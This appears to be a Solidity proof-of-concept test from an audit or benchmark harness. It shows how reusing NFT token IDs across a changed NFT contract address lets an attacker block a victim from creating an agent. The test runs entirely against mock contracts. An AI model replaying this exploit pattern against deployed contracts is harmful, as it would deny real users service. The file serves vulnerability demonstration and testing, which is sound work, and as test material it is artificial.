// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_26_L04_r1 is ExhibitHarness {
    address constant BOB = address(0xB0B);
    address constant ALICE = address(0xA11CE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _victim(BOB);
        _attacker(ALICE);

        MockERC721 nftA = new MockERC721();
        MockERC721 nftB = new MockERC721();
        MockERC721 nftC = new MockERC721();

        blueprint.setNFTContractAddress(address(nftA));

        _beforeProbe(nftA);
        _attack(nftA);

        blueprint.setNFTContractAddress(address(nftB));
        blueprint.setNFTContractAddress(address(nftC));

        _afterProbe(nftC);
    }

    function _beforeProbe(MockERC721 nftA) private {
        nftA.mint(BOB, 5);
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            bytes32(uint256(1)),
            "proposal",
            address(0),
            "server",
            uint256(5)
        );
        vm.prank(BOB);
        (bool ok, ) = _probe("createAgentWithNFT", address(blueprint), data);
        assertTrue(ok, "before probe failed");
    }

    function _attack(MockERC721 nftA) private {
        nftA.mint(ALICE, 4);
        vm.prank(ALICE);
        blueprint.createAgentWithNFT(
            bytes32(uint256(2)),
            "proposal",
            address(0),
            "server",
            4
        );
    }

    function _afterProbe(MockERC721 nftC) private {
        nftC.mint(BOB, 4);
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            bytes32(uint256(3)),
            "proposal",
            address(0),
            "server",
            uint256(4)
        );
        vm.prank(BOB);
        (bool ok, ) = _probe("createAgentWithNFT", address(blueprint), data);
        assertFalse(ok, "after probe should revert");
    }
}
